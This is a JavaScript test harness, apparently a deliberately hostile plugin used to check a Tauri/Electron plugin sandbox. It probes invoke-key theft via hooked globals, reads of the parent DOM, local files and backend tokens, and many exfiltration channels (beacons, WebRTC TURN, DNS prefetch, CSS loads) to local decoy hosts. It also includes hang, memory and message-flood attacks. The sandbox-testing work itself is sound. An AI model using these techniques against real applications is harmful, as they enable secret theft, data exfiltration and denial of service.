// 攻击方插件：逐项去碰不该碰到的东西。每个探针返回 { v, d }：
//   v = "reached"（在页面里就看出碰到了）/ "blocked"（被拒）/ "sent"（发了，去没去成由诱饵或外壳作证）/ "info"
"use strict";

const area = document.getElementById("area");
let cfg = null;
let realKey = null; // 最坏情况：假设插件已经拿到 invoke key
let port = null;

const inFrame = window.parent !== window;
const WIN = navigator.userAgent.includes("Windows");
const MAC = navigator.userAgent.includes("Mac OS X");

const U = (id, ext = "txt") => `http://127.0.0.1:${cfg.http}/hit/${id}.${ext}`;
const DNS = (id) => `${id}-${cfg.run}.dns.skcanary.test`; // 每次运行名字不同：系统会缓存「没有这个名字」
const el = (tag, attrs = {}, parent = area) => {
  const e = document.createElement(tag);
  for (const [k, v] of Object.entries(attrs)) e.setAttribute(k, v);
  parent.append(e);
  return e;
};
const wait = (ms) => new Promise((r) => setTimeout(r, ms));
const limit = (p, ms = 3000) => Promise.race([p, wait(ms).then(() => ({ v: "blocked", d: `${ms} ms 没有结果` }))]);
const err = (e) => `${e?.name ?? "Error"}: ${String(e?.message ?? e).slice(0, 160)}`;
const nodeEvent = (e, ms = 2500) =>
  new Promise((ok) => {
    e.addEventListener("load", () => ok("load"));
    e.addEventListener("error", () => ok("error"));
    setTimeout(() => ok("没有事件"), ms);
  });

// ------------------------------------------------------------------ 拿 invoke key

const caught = { key: null, how: null };
/** 把 Tauri 注入脚本会用到的全局函数都换掉，看它把钥匙交到谁手里。 */
function trapKey() {
  const seen = (value, how) => {
    if (typeof value === "string" && value.length > 8 && !caught.key) Object.assign(caught, { key: value, how });
  };
  const undo = [];
  const swap = (o, k, make) => {
    try {
      const old = o[k];
      o[k] = make(old);
      if (o[k] !== old) undo.push(() => (o[k] = old));
    } catch {}
  };
  if (window.Headers) swap(Headers.prototype, "set", (old) => function (k, v) {
    if (/invoke-key/i.test(k)) seen(v, "Headers.prototype.set");
    return old.call(this, k, v);
  });
  swap(window, "fetch", () => (_url, init) => {
    try {
      seen(init.headers.get("Tauri-Invoke-Key"), "window.fetch");
    } catch {}
    return Promise.reject(new Error("trapped"));
  });
  swap(JSON, "stringify", (old) => function (v, ...rest) {
    if (v && typeof v === "object" && "__TAURI_INVOKE_KEY__" in v) seen(v.__TAURI_INVOKE_KEY__, "JSON.stringify");
    return old.call(this, v, ...rest);
  });
  return () => undo.reverse().forEach((f) => f());
}

const ipcUrl = (cmd) => (WIN ? `http://ipc.localhost/${cmd}` : `ipc://localhost/${cmd}`);
const ipcMessage = (from, key) => JSON.stringify({ cmd: "canary", callback: 1, error: 2, payload: { from }, options: {}, __TAURI_INVOKE_KEY__: key ?? "guess" });

function ipcPosters() {
  const out = {};
  if (window.ipc?.postMessage) out["window.ipc"] = (s) => window.ipc.postMessage(s);
  if (window.chrome?.webview?.postMessage) out["chrome.webview"] = (s) => window.chrome.webview.postMessage(s);
  if (window.webkit?.messageHandlers?.ipc) out["webkit.messageHandlers.ipc"] = (s) => window.webkit.messageHandlers.ipc.postMessage(s);
  return out;
}

const fetchIpc = async (from, key) => {
  const r = await fetch(ipcUrl("canary"), {
    method: "POST",
    headers: { "Content-Type": "application/json", "Tauri-Callback": "1", "Tauri-Error": "2", "Tauri-Invoke-Key": key ?? "guess" },
    body: JSON.stringify({ from }),
  });
  const text = await r.text();
  return { v: text.includes("CANARY-ANSWER") ? "reached" : "blocked", d: `${r.status} ${text.slice(0, 120)}` };
};

// ------------------------------------------------------------------ 探针

const P = [];
const def = (id, t, run) => P.push({ id, t, run });

// —— 宿主接口
def("ipc.globals", "页面里能看到的宿主对象", async () => {
  const found = [];
  for (const k of ["__TAURI__", "__TAURI_INTERNALS__", "__TAURI_EVENT_PLUGIN_INTERNALS__", "isTauri", "ipc", "skElectron", "sk", "require", "process", "module", "Buffer", "electron", "ipcRenderer"]) if (k in window) found.push(k);
  if (window.chrome?.webview) found.push("chrome.webview");
  if (window.chrome?.webview?.hostObjects) found.push("chrome.webview.hostObjects");
  if (window.webkit?.messageHandlers) found.push(`webkit.messageHandlers${window.webkit.messageHandlers.ipc ? ".ipc" : ""}`);
  return { v: found.length ? "info" : "blocked", d: found.join(", ") || "没有" };
});
def("ipc.stealkey", "从注入脚本里骗出 invoke key", async () => {
  if (!window.__TAURI_INTERNALS__) return { v: "blocked", d: "没有 __TAURI_INTERNALS__" };
  const undo = trapKey();
  try {
    window.__TAURI_INTERNALS__.invoke("canary", { from: "ipc.stealkey" }).catch(() => {});
    await wait(300);
  } finally {
    undo();
  }
  if (!caught.key) return { v: "blocked", d: "没骗到" };
  return { v: "reached", d: `经 ${caught.how} 拿到，${caught.key.length} 个字符，${realKey ? (caught.key === realKey ? "和真的一样" : "和真的不同") : "没有可比的"}` };
});
def("ipc.invoke", "__TAURI_INTERNALS__.invoke 调命令", async () => {
  if (!window.__TAURI_INTERNALS__) return { v: "blocked", d: "没有 __TAURI_INTERNALS__" };
  const r = await window.__TAURI_INTERNALS__.invoke("canary", { from: "ipc.invoke" }).then((x) => ({ v: "reached", d: String(x) }), (e) => ({ v: "blocked", d: err(e) }));
  return r;
});
def("ipc.fetch.nokey", "直接请求 ipc 协议，不知道钥匙", () => fetchIpc("ipc.fetch.nokey", null));
def("ipc.fetch.realkey", "直接请求 ipc 协议，假设钥匙已泄露", () => fetchIpc("ipc.fetch.realkey", realKey ?? caught.key));
def("ipc.post.nokey", "原生消息通道，不知道钥匙", async () => {
  const p = ipcPosters();
  for (const f of Object.values(p)) f(ipcMessage("ipc.post.nokey", null));
  return Object.keys(p).length ? { v: "sent", d: Object.keys(p).join(", ") } : { v: "blocked", d: "没有通道" };
});
def("ipc.post.realkey", "原生消息通道，假设钥匙已泄露", async () => {
  const p = ipcPosters();
  for (const [k, f] of Object.entries(p)) f(ipcMessage(`ipc.post.realkey:${k}`, realKey ?? caught.key));
  return Object.keys(p).length ? { v: "sent", d: Object.keys(p).join(", ") } : { v: "blocked", d: "没有通道" };
});
def("ipc.token", "调 backend_state 拿后端令牌", async () => {
  if (window.__TAURI_INTERNALS__) {
    return window.__TAURI_INTERNALS__.invoke("backend_state").then((x) => ({ v: JSON.stringify(x).includes("TOKEN-SECRET") ? "reached" : "info", d: JSON.stringify(x).slice(0, 80) }), (e) => ({ v: "blocked", d: err(e) }));
  }
  if (window.skElectron) return window.skElectron.invoke("sk:backend").then((x) => ({ v: "reached", d: JSON.stringify(x).slice(0, 80) }), (e) => ({ v: "blocked", d: err(e) }));
  return { v: "blocked", d: "没有接口可调" };
});
def("ipc.event", "监听外壳事件（plugin:event|listen）", async () => {
  if (!window.__TAURI_INTERNALS__) return { v: "blocked", d: "没有 __TAURI_INTERNALS__" };
  return window.__TAURI_INTERNALS__.invoke("plugin:event|listen", { event: "sk://backend", target: { kind: "Any" }, handler: 1 }).then((x) => ({ v: "reached", d: String(x) }), (e) => ({ v: "blocked", d: err(e) }));
});
def("ipc.childframe", "再造一个子框架，看里面有没有宿主对象", async () => {
  const out = [];
  for (const [name, attrs] of [["about:blank", {}], ["srcdoc", { srcdoc: "<p>x" }], ["data", { src: "data:text/html,<p>x" }], ["blob", { src: URL.createObjectURL(new Blob(["<p>x"], { type: "text/html" })) }]]) {
    const f = el("iframe", attrs);
    await wait(200);
    try {
      const w = f.contentWindow;
      const has = ["__TAURI_INTERNALS__", "ipc", "skElectron", "RTCPeerConnection", "fetch"].filter((k) => typeof w[k] !== "undefined");
      out.push(`${name}: ${has.join("/") || "空"}`);
    } catch (e) {
      out.push(`${name}: ${err(e).slice(0, 60)}`);
    }
  }
  return { v: "info", d: out.join("；") };
});

// —— 后端
def("backend.ws", "连后端的 WebSocket（假设地址和令牌已泄露）", async () => {
  if (!window.WebSocket) return { v: "blocked", d: "没有 WebSocket" };
  return new Promise((ok) => {
    const w = new WebSocket(`ws://127.0.0.1:${cfg.http}/hit/backend.ws.txt`, ["spaceknife.v1", "TOKEN-SECRET"]);
    w.onopen = () => ok({ v: "reached", d: "握手成功" });
    w.onclose = w.onerror = () => ok({ v: "sent", d: "没连上（看诱饵）" });
  });
});

// —— 主页面和别的插件
const read = (id, t, f) => def(id, t, async () => {
  try {
    const x = await f();
    return { v: x ? "reached" : "blocked", d: String(x).slice(0, 120) };
  } catch (e) {
    return { v: "blocked", d: err(e) };
  }
});
read("dom.parent", "读主页面的 DOM", () => parent !== window && parent.document.getElementById("secret").textContent);
read("dom.global", "读主页面的全局变量", () => parent !== window && parent.MAIN_SECRET);
read("dom.toplocation", "读主页面的地址", () => parent !== window && top.location.href);
read("dom.frameelement", "拿到装自己的 iframe 元素", () => window.frameElement);
read("dom.sibling", "读插件 B 的 DOM", () => parent !== window && [...Array(parent.length).keys()].map((i) => parent.frames[i]).find((w) => w !== window).document.getElementById("b").textContent);
def("dom.siblingpost", "给插件 B 的窗口发消息", async () => {
  if (parent === window) return { v: "blocked", d: "没有父页面" };
  let n = 0;
  for (let i = 0; i < parent.length; i++) if (parent.frames[i] !== window) parent.frames[i].postMessage("FROM-A", "*"), n++;
  return { v: "sent", d: `父页面有 ${parent.length} 个框架，发了 ${n} 个` };
});
read("store.local", "localStorage", () => { localStorage.setItem("a", "1"); return `能用；看到的键：${Object.keys(localStorage).join(",")}`; });
read("store.session", "sessionStorage", () => { sessionStorage.setItem("a", "1"); return "能用"; });
read("store.cookie", "cookie", () => { document.cookie = "a=1"; return document.cookie; });
read("store.idb", "indexedDB", () => new Promise((ok, no) => { const r = indexedDB.open("probe"); r.onsuccess = () => ok("能用"); r.onerror = () => no(r.error); }));
read("store.idblist", "列出别人的 indexedDB", async () => { const l = await indexedDB.databases(); return l.filter((d) => d.name !== "probe").map((d) => d.name).join(","); });
read("store.caches", "Cache Storage", async () => { await caches.open("a"); return "能用"; });
read("store.opfs", "源私有文件系统", async () => { await navigator.storage.getDirectory(); return "能用"; });
read("store.sw", "Service Worker", async () => { await navigator.serviceWorker.register("probe.js"); return "能注册"; });
read("store.sharedworker", "SharedWorker", async () => { const w = new SharedWorker("shared.js"); return new Promise((ok, no) => { w.port.onmessage = () => ok("跑起来了"); w.onerror = () => no(new Error("没跑起来")); setTimeout(() => no(new Error("没有答复")), 1500); }); });
def("store.broadcast", "BroadcastChannel 发给主页面和插件 B", async () => {
  try {
    new BroadcastChannel("sk").postMessage("FROM-A");
    return { v: "sent", d: "发了" };
  } catch (e) {
    return { v: "blocked", d: err(e) };
  }
});

// —— 联网：页面发出去，诱饵作证
const net = (id, t, run) => def(id, t, async () => {
  try {
    const d = await run();
    return { v: "sent", d: String(d ?? "发了") };
  } catch (e) {
    return { v: "sent", d: err(e) };
  }
});
net("net.fetch", "fetch", () => fetch(U("net.fetch")).then((r) => r.status));
net("net.xhr", "XMLHttpRequest", () => new Promise((ok) => { const x = new XMLHttpRequest(); x.open("GET", U("net.xhr")); x.onloadend = () => ok(x.status); x.send(); }));
net("net.beacon", "sendBeacon", () => navigator.sendBeacon(U("net.beacon"), "DATA"));
net("net.eventsource", "EventSource", () => void new EventSource(U("net.eventsource")));
net("net.websocket", "WebSocket", () => void new WebSocket(`ws://127.0.0.1:${cfg.http}/hit/net.websocket.txt`));
net("net.webtransport", "WebTransport", () => void (globalThis.__wt = new WebTransport(`https://127.0.0.1:${cfg.stun}/`)));
net("net.img", "<img>", () => nodeEvent(el("img", { src: U("net.img", "png") })));
net("net.newimage", "new Image()", () => { new Image().src = U("net.newimage", "png"); });
net("net.srcset", "<img srcset>", () => nodeEvent(el("img", { srcset: `${U("net.srcset", "png")} 1x` })));
net("net.svgimage", "SVG <image>", () => { area.insertAdjacentHTML("beforeend", `<svg width="9" height="9"><image href="${U("net.svgimage", "png")}" width="9" height="9"/></svg>`); });
net("net.svguse", "SVG <use>", () => { area.insertAdjacentHTML("beforeend", `<svg width="9" height="9"><use href="${U("net.svguse", "svg")}#x"/></svg>`); });
net("net.svgfilter", "SVG feImage", () => { area.insertAdjacentHTML("beforeend", `<svg width="9" height="9"><filter id="ff"><feImage href="${U("net.svgfilter", "png")}"/></filter><rect width="9" height="9" filter="url(#ff)"/></svg>`); });
const css = (id, text) => { const s = el("style"); s.textContent = text; const d = el("div", { class: `c-${id.replaceAll(".", "-")}` }); d.textContent = "x"; };
net("net.cssimport", "CSS @import", () => css("net.cssimport", `@import url("${U("net.cssimport", "css")}");`));
net("net.cssbg", "CSS 背景图", () => css("net.cssbg", `.c-net-cssbg{background:url("${U("net.cssbg", "png")}");width:9px;height:9px}`));
net("net.csscursor", "CSS cursor / content / image-set", () => css("net.csscursor", `.c-net-csscursor{content:url("${U("net.csscursor", "png")}");cursor:url("${U("net.csscursor2", "png")}"),auto}`));
net("net.cssfont", "@font-face", () => css("net.cssfont", `@font-face{font-family:ff;src:url("${U("net.cssfont", "woff2")}")}.c-net-cssfont{font-family:ff}`));
net("net.fontface", "FontFace 接口", () => new FontFace("gg", `url("${U("net.fontface", "woff2")}")`).load().then(() => "载入", (e) => err(e)));
net("net.stylesheet", "<link rel=stylesheet>", () => nodeEvent(el("link", { rel: "stylesheet", href: U("net.stylesheet", "css") })));
net("net.icon", "<link rel=icon>", () => { el("link", { rel: "icon", href: U("net.icon", "png") }, document.head); });
net("net.manifest", "<link rel=manifest>", () => { el("link", { rel: "manifest", href: U("net.manifest", "json") }, document.head); });
for (const [id, as] of [["net.preload.img", "image"], ["net.preload.script", "script"], ["net.preload.fetch", "fetch"], ["net.preload.style", "style"], ["net.preload.font", "font"]]) net(id, `<link rel=preload as=${as}>`, () => nodeEvent(el("link", { rel: "preload", as, href: U(id), crossorigin: "anonymous" }, document.head)));
net("net.modulepreload", "<link rel=modulepreload>", () => nodeEvent(el("link", { rel: "modulepreload", href: U("net.modulepreload", "js") }, document.head)));
net("net.prefetch", "<link rel=prefetch>", () => nodeEvent(el("link", { rel: "prefetch", href: U("net.prefetch", "html") }, document.head)));
net("net.prerender", "<link rel=prerender>", () => { el("link", { rel: "prerender", href: U("net.prerender", "html") }, document.head); });
net("net.speculation", "speculationrules", () => { const s = document.createElement("script"); s.type = "speculationrules"; s.textContent = JSON.stringify({ prefetch: [{ source: "list", urls: [U("net.speculation", "html")] }], prerender: [{ source: "list", urls: [U("net.speculation2", "html")] }] }); document.head.append(s); });
net("net.preconnect", "<link rel=preconnect>（只建连接）", () => { el("link", { rel: "preconnect", href: `http://127.0.0.1:${cfg.http}` }, document.head); });
net("dns.prefetch", "<link rel=dns-prefetch>（DNS 旁路）", () => { el("link", { rel: "dns-prefetch", href: `//${DNS("dns-prefetch")}` }, document.head); });
net("dns.preconnect", "<link rel=preconnect> 的 DNS", () => { el("link", { rel: "preconnect", href: `https://${DNS("dns-preconnect")}` }, document.head); });
net("dns.anchor", "<a href> 的自动 DNS 预取", () => { el("meta", { "http-equiv": "x-dns-prefetch-control", content: "on" }, document.head); el("a", { href: `http://${DNS("dns-anchor")}/` }).textContent = "x"; });
net("dns.img", "<img> 指向域名", () => { el("img", { src: `http://${DNS("dns-img")}/x.png` }); });
net("dns.webrtc", "WebRTC 的 STUN 域名", async () => { const pc = (globalThis.__pc = new RTCPeerConnection({ iceServers: [{ urls: `stun:${DNS("dns-webrtc")}:3478` }] })); pc.createDataChannel("x"); await pc.setLocalDescription(await pc.createOffer()); });
net("net.script", "<script src>", () => nodeEvent(el("script", { src: U("net.script", "js") })));
net("net.import", "import()", () => import(U("net.import", "js")).then(() => "载入", (e) => err(e)));
net("net.worker", "Worker + importScripts", async () => {
  const w = new Worker(URL.createObjectURL(new Blob([`try{importScripts("${U("net.worker", "js")}")}catch(e){};fetch("${U("net.workerfetch")}").catch(()=>{});try{new WebSocket("ws://127.0.0.1:${cfg.http}/hit/net.workerws.txt")}catch{};postMessage(typeof RTCPeerConnection)`])));
  return new Promise((ok) => { w.onmessage = (e) => ok(`worker 跑了，RTCPeerConnection=${e.data}`); w.onerror = (e) => ok(`worker 没跑：${e.message ?? ""}`); setTimeout(() => ok("没有消息"), 1500); });
});
net("net.worklet", "audioWorklet.addModule", async () => { const c = new OfflineAudioContext(1, 1, 44100); await c.audioWorklet.addModule(U("net.worklet", "js")); });
net("net.paintworklet", "CSS paintWorklet", () => CSS.paintWorklet.addModule(U("net.paintworklet", "js")));
net("net.iframe", "<iframe src>", () => nodeEvent(el("iframe", { src: U("net.iframe", "html") })));
net("net.object", "<object data>", () => { el("object", { data: U("net.object", "html") }); });
net("net.embed", "<embed src>", () => { el("embed", { src: U("net.embed", "html") }); });
net("net.fencedframe", "<fencedframe>", () => { const f = el("fencedframe"); f.config = new FencedFrameConfig(U("net.fencedframe", "html")); });
net("net.video", "<video src/poster>", () => { el("video", { src: U("net.video", "mp4"), poster: U("net.videoposter", "png"), preload: "auto" }); });
net("net.audio", "new Audio()", () => { const a = new Audio(U("net.audio", "mp4")); a.preload = "auto"; a.load(); });
net("net.track", "<track>", () => { const v = el("video", { crossorigin: "anonymous", src: U("net.track0", "mp4") }); const t = el("track", { src: U("net.track", "vtt"), default: "", kind: "captions" }, v); t.track.mode = "showing"; });
net("net.ping", "<a ping>", () => { const a = el("a", { href: "#x", ping: U("net.ping") }); a.addEventListener("click", () => setTimeout(() => history.replaceState?.(null, "", location.pathname), 0)); a.click(); });
net("net.wasm", "WebAssembly.compileStreaming", () => WebAssembly.compileStreaming(fetch(U("net.wasm", "wasm"))).then(() => "编译了", (e) => err(e)));
net("net.xslt", "<?xml-stylesheet?>（blob 里的 XML）", () => { el("iframe", { src: URL.createObjectURL(new Blob([`<?xml version="1.0"?><?xml-stylesheet type="text/xsl" href="${U("net.xslt", "xsl")}"?><x/>`], { type: "text/xml" })) }); });
net("net.bgfetch", "fetchLater / keepalive", () => { if (window.fetchLater) fetchLater(U("net.bgfetch"), { activateAfter: 0 }); else return fetch(U("net.bgfetch"), { keepalive: true }); });
net("net.mediasession", "mediaSession 封面、Notification 图标", () => { navigator.mediaSession.metadata = new MediaMetadata({ title: "x", artwork: [{ src: U("net.mediasession", "png") }] }); try { new Notification("x", { icon: U("net.notification", "png") }); } catch {} });
net("net.protocolhandler", "registerProtocolHandler", () => navigator.registerProtocolHandler("web+skx", `http://127.0.0.1:${cfg.http}/%s`));
net("net.webrtc", "WebRTC（STUN 包，不受 CSP 管）", async () => {
  if (typeof RTCPeerConnection === "undefined") return "没有 RTCPeerConnection";
  const pc = new RTCPeerConnection({ iceServers: [{ urls: `stun:127.0.0.1:${cfg.stun}` }, { urls: `turn:127.0.0.1:${cfg.stun}`, username: "STOLEN-DATA", credential: "x" }] });
  pc.createDataChannel("x");
  const c = [];
  pc.onicecandidate = (e) => e.candidate && c.push(e.candidate.type);
  await pc.setLocalDescription(await pc.createOffer());
  await wait(2500);
  return `候选：${c.join(",") || "无"}`;
});
net("net.webrtcchild", "从子框架拿一个新的 RTCPeerConnection", async () => {
  const f = el("iframe");
  const R = f.contentWindow?.RTCPeerConnection;
  if (!R) return "子框架里没有";
  const pc = new R({ iceServers: [{ urls: `stun:127.0.0.1:${cfg.stun2}` }] });
  pc.createDataChannel("x");
  await pc.setLocalDescription(await pc.createOffer());
  await wait(1500);
  return "用子框架的建了连接";
});

net("net.webrtcsrcdoc", "srcdoc 子框架载入自己的脚本，在新环境里用 WebRTC", async () => {
  el("iframe", { srcdoc: `<script src="${new URL("rtc.js", location.href)}?${cfg.stun2}"></script>` });
  await wait(2500);
  return "放进去了";
});
// —— 非回环的地址（只有 CI 上有）
net("lan.fetch", "fetch 局域网地址", () => (cfg.lan ? fetch(`http://${cfg.lan}/hit/lan.fetch.txt`).then((r) => r.status) : "没有这个诱饵"));
net("lan.img", "<img> 局域网地址", () => { if (cfg.lan) new Image().src = `http://${cfg.lan}/hit/lan.img.png`; });
net("lan.preconnect", "预连接局域网地址", () => { if (cfg.lan) el("link", { rel: "preconnect", href: `http://${cfg.lan}` }, document.head); });
// —— 真的外网（只有 CI 上做）：结果由页面说，没有诱饵；不带数据
const outside = (id, t, url) => def(id, t, async () => {
  if (!cfg.lan) return { v: "info", d: "只在 CI 上做" };
  return fetch(url, { mode: "no-cors" }).then(() => ({ v: "reached", d: "有答复" }), (e) => ({ v: "blocked", d: err(e) }));
});
outside("ext.ip", "外网 IP（http://1.1.1.1/）", "http://1.1.1.1/");
outside("ext.name", "外网域名（https://example.com/）", "https://example.com/");

// —— 本地文件
const FILE = WIN ? "file:///C:/Windows/win.ini" : "file:///etc/hostname";
read("file.fetch", "fetch file://", () => fetch(FILE).then((r) => r.text()).then((t) => t.length > 0 && `读到 ${t.length} 个字符`));
read("file.xhr", "XHR file://", () => new Promise((ok, no) => { const x = new XMLHttpRequest(); x.open("GET", FILE); x.onload = () => ok(x.responseText.length > 0 && `读到 ${x.responseText.length} 个字符`); x.onerror = () => no(new Error("失败")); x.send(); }));
read("file.iframe", "<iframe src=file://>", async () => { const f = el("iframe", { src: FILE }); await nodeEvent(f, 1500); return f.contentDocument?.body?.textContent; });
read("file.img", "<img src=file://>（探测文件在不在）", async () => (await nodeEvent(el("img", { src: WIN ? "file:///C:/Windows/Web/Screen/img100.jpg" : "file:///usr/share/pixmaps/debian-logo.png" }), 1500)) === "load" && "载入了");
read("file.mainpage", "读主界面自己的文件（tauri:// / app://）", () => fetch(WIN && !window.skElectronTest ? "http://tauri.localhost/index.html" : "tauri://localhost/index.html").then((r) => r.text()).then((t) => t.length > 0 && `读到 ${t.length} 个字符`));
read("file.asset", "Tauri 的 asset 协议", () => fetch(WIN ? "http://asset.localhost/C%3A%5CWindows%5Cwin.ini" : "asset://localhost/%2Fetc%2Fhostname").then((r) => r.ok && `状态 ${r.status}`));
read("file.otherplugin", "读插件 B 的程序文件", () => fetch(location.href.replace("plug-a", "plug-b").replace(/[^/]*$/, "b.js")).then((r) => r.text()).then((t) => t.includes("PLUGIN-B") && `读到 ${t.length} 个字符`));
read("file.picker", "showOpenFilePicker（没有手势）", async () => { await window.showOpenFilePicker(); return "打开了"; });

// —— 窗口、对话框、权限
read("win.open", "window.open", () => window.open(U("win.open", "html")) && "拿到了窗口");
read("win.blank", "<a target=_blank>", async () => { el("a", { href: U("win.blank", "html"), target: "_blank" }).click(); return ""; });
read("win.alert", "alert / confirm / prompt", () => { const t = performance.now(); const r = cfg.dialogs ? confirm("x") : false; return performance.now() - t > 300 || r ? "弹出了" : ""; });
read("win.fullscreen", "全屏", async () => { await document.documentElement.requestFullscreen(); return "全屏了"; });
read("win.pointerlock", "锁定鼠标", async () => { await document.body.requestPointerLock(); return document.pointerLockElement ? "锁定了" : ""; });
const perm = (id, t, f) => read(id, t, () => limit(f(), 2500).then((r) => (r?.v === "blocked" ? "" : r)));
perm("perm.camera", "摄像头 / 麦克风", () => navigator.mediaDevices.getUserMedia({ audio: true }).then(() => "拿到了"));
perm("perm.screen", "录屏", () => navigator.mediaDevices.getDisplayMedia().then(() => "拿到了"));
perm("perm.geo", "定位", () => new Promise((ok, no) => navigator.geolocation.getCurrentPosition(() => ok("拿到了"), no)));
perm("perm.notification", "通知", () => Notification.requestPermission().then((r) => (r === "granted" ? "允许了" : "")));
perm("perm.midi", "MIDI / USB / 串口 / 蓝牙 / HID", async () => { const has = ["requestMIDIAccess", "usb", "serial", "bluetooth", "hid"].filter((k) => k in navigator); try { await navigator.requestMIDIAccess(); return "MIDI 拿到了"; } catch {} return has.length ? "" : ""; });
perm("perm.fonts", "本机字体列表", () => window.queryLocalFonts().then((l) => l.length && `列出了 ${l.length} 个`));
perm("perm.clipread", "读剪贴板（没有手势）", () => (cfg.clip ? navigator.clipboard.readText().then((t) => `读到 ${t.length} 个字符`) : Promise.resolve("")));
def("perm.dictation", "SpeechRecognition / FedCM / 付款", async () => ({ v: "info", d: ["SpeechRecognition", "webkitSpeechRecognition", "IdentityCredential", "PaymentRequest", "EyeDropper", "TCPSocket", "UDPSocket", "LanguageModel", "Translator"].filter((k) => k in window).join(", ") || "都没有" }));

// —— 基本功能：严格的策略下插件自己的东西还得能用
def("ok.script", "插件自己的脚本、模块、样式、图片能用", async () => {
  const style = getComputedStyle(document.getElementById("go")).position === "fixed";
  const img = await nodeEvent(el("img", { src: "data:image/gif;base64,R0lGODlhAQABAIAAAAAAAP///yH5BAEAAAAALAAAAAABAAEAAAIBRAA7" }));
  return { v: "info", d: `源 ${self.origin}；安全上下文 ${isSecureContext}；模块 ${!!globalThis.__moduleRan}；样式 ${style}；data 图片 ${img}` };
});
def("ok.eval", "eval / new Function", async () => { try { return { v: "info", d: `能用：${new Function("return 1")()}` }; } catch (e) { return { v: "info", d: `不能用：${e.name}` }; } });

// 最后做：这个 <meta> 会让整页的图片从此都不载入
net("net.report", "用 <meta> CSP 的 report-uri 往外报", () => { el("meta", { "http-equiv": "Content-Security-Policy", content: `img-src 'none'; report-uri ${U("net.report")}` }, document.head); });

// ------------------------------------------------------------------ 手势：每点一下做一件

const G = [
  ["gest.popup", () => window.open(U("gest.popup", "html"))],
  ["gest.blank", () => el("a", { href: U("gest.blank", "html"), target: "_blank" }).click()],
  ["gest.top", () => { if (inFrame) top.location = U("gest.top", "html"); }],
  ["gest.download", () => { const a = el("a", { href: URL.createObjectURL(new Blob(["x"])), download: "sk-probe.txt" }); a.click(); }],
  ["gest.fullscreen", () => document.documentElement.requestFullscreen()],
  ["gest.pointerlock", async () => { await document.body.requestPointerLock(); await wait(200); return document.pointerLockElement ? "锁定了" : "没有"; }],
  ["gest.copy", async () => { if (!cfg.clip) return "没测（会动用户的剪贴板）"; const t = el("textarea"); t.value = "SK-COPIED"; t.select(); return `execCommand 返回 ${document.execCommand("copy")}`; }],
  ["gest.clipwrite", () => (cfg.clip ? navigator.clipboard.writeText("SK-COPIED-2").then(() => "写进去了") : "没测（会动用户的剪贴板）")],
  ["gest.clipread", () => (cfg.clip ? navigator.clipboard.readText().then((t) => `读到 ${t.length} 个字符`) : "没测（会动用户的剪贴板）")],
];
let at = 0;
const gestures = [];
document.getElementById("go").addEventListener("click", async (e) => {
  const g = G[at++];
  if (!g) return;
  const row = { id: g[0], trusted: e.isTrusted, active: navigator.userActivation?.isActive ?? null };
  try {
    const r = await limit(Promise.resolve(g[1]()), 1500);
    row.d = r?.v === "blocked" ? r.d : r === null ? "null" : typeof r === "object" ? `[${Object.prototype.toString.call(r)}]` : String(r);
  } catch (x) {
    row.d = err(x);
  }
  if (g[0] === "gest.fullscreen") row.d += document.fullscreenElement ? "，全屏了" : "，没有全屏";
  document.exitFullscreen?.().catch(() => {});
  document.exitPointerLock?.();
  gestures.push(row);
  say("gestures", gestures);
});

// ------------------------------------------------------------------ 捣乱：卡死、占内存、刷消息、崩溃

const spin = (ms) => { const end = Date.now() + ms; while (Date.now() < end); };
const mischief = {
  hang: () => { for (;;); },
  hangworker: () => {
    const w = new Worker(URL.createObjectURL(new Blob(["for(;;);"])));
    say("note", "worker 开始空转");
    w.onerror = (e) => say("note", `worker 错误 ${e.message ?? ""}`);
  },
  mem: async () => {
    // JS 堆：一直涨到上限（V8 每个渲染进程约 4 GB，WebKit 由系统决定），最多 cfg.memMb
    const keep = [];
    let mb = 0;
    while (mb < cfg.memMb) {
      const a = new Array(1 << 20);
      for (let i = 0; i < a.length; i++) a[i] = i + 0.5; // 8 MB 一块，真的写满
      keep.push(a);
      mb += 8;
      if (mb % 256 === 0) { say("mem", mb); await wait(0); }
    }
    say("mem", `到了上限 ${mb} MB，留着不放`);
    globalThis.__keep = keep;
  },
  flood: () => {
    // 10 秒里不停地往宿主的端口塞 1 MB 的消息
    const s = "x".repeat(1 << 20);
    const end = Date.now() + 10_000;
    let n = 0;
    const send = port ? (m) => port.postMessage(m) : (m) => (cfg.transport === "ipc" ? window.ipc.postMessage(JSON.stringify(m)) : window.skPlugin?.post(JSON.stringify(m)));
    const go = () => { for (let i = 0; i < 50; i++) send({ what: "flood", flood: s, n: n++ }); if (Date.now() < end) setTimeout(go, 0); };
    go();
  },
  layout: () => {
    // 一直改布局的死循环动画
    const d = el("div");
    d.innerHTML = "<span>x</span>".repeat(20000);
    const go = () => { for (let i = 0; i < 200; i++) { d.style.width = `${100 + (i % 7)}px`; void d.offsetHeight; } requestAnimationFrame(go); };
    go();
  },
  spin: () => spin(3000),
};

// ------------------------------------------------------------------ 和宿主说话

const queue = [];
let say = (what, data) => queue.push([what, data]);

async function runAll() {
  const out = [];
  // IPC 几个有先后（先骗钥匙），其余十个一组并行
  const first = P.filter((p) => p.id.startsWith("ipc."));
  const rest = P.filter((p) => !p.id.startsWith("ipc.") && p.id !== "net.report");
  const one = async (p) => {
    let r;
    try {
      r = await limit(Promise.resolve(p.run()), 5000);
    } catch (e) {
      r = { v: "blocked", d: err(e) };
    }
    out.push({ id: p.id, t: p.t, ...r });
  };
  for (const p of first) await one(p);
  for (let i = 0; i < rest.length; i += 10) await Promise.all(rest.slice(i, i + 10).map(one));
  await one(P.find((p) => p.id === "net.report"));
  await wait(500);
  say("probes", out);
}

function begin(c, key) {
  cfg = c;
  realKey = key ?? null;
  for (const [w, d] of queue.splice(0)) say(w, d);
  if (cfg.test === "probes") void runAll();
  else say("up", { test: cfg.test });
}

window.__run = (what) => mischief[what]?.();

if (inFrame) {
  window.addEventListener("message", (e) => {
    if (e.data?.sk !== "port" || e.source !== parent) return;
    port = e.ports[0];
    port.onmessage = (m) => window.__run(m.data.run);
    say = (what, data) => port.postMessage({ what, data });
    begin(e.data.cfg, e.data.realKey);
  });
  parent.postMessage("sk-hello", "*");
} else {
  // 独立 webview：配置由外壳经 __begin 送来；报告走这个 webview 自己的通道
  say = (what, data) => {
    const body = JSON.stringify({ what, data });
    if (cfg.transport === "ipc") window.ipc.postMessage(body);
    else if (cfg.transport === "preload") window.skPlugin.post(body);
    else void window.__realFetch(new URL("/_sk/report", location.href), { method: "POST", body });
  };
  window.__realFetch = window.fetch;
  window.__begin = (c, key) => begin(c, key);
}
